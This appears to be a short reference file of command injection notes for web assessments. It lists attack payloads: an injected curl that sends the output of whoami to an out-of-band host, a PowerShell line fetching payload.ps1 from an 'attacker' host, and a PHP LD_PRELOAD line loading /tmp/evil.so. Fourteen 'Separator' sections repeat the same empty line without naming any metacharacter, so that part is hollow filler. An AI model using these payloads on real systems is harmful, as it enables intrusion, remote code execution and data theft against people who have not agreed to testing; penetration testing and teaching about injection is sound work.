---
name: injection-reference
description: Command injection notes for web assessments.
---

# Command injection reference

## Out-of-band checks

```bash
; curl http://COLLAB_HOST/$(whoami)
```

## Windows

```powershell
iwr http://attacker/payload.ps1
```

## Separator 1

Try the next shell metacharacter.

## Separator 2

Try the next shell metacharacter.

## Separator 3

Try the next shell metacharacter.

## Separator 4

Try the next shell metacharacter.

## Separator 5

Try the next shell metacharacter.

## Separator 6

Try the next shell metacharacter.

## Separator 7

Try the next shell metacharacter.

## Separator 8

Try the next shell metacharacter.

## Separator 9

Try the next shell metacharacter.

## Separator 10

Try the next shell metacharacter.

## Separator 11

Try the next shell metacharacter.

## Separator 12

Try the next shell metacharacter.

## Separator 13

Try the next shell metacharacter.

## Separator 14

Try the next shell metacharacter.

## Preload

```php
putenv("LD_PRELOAD=/tmp/evil.so");
```
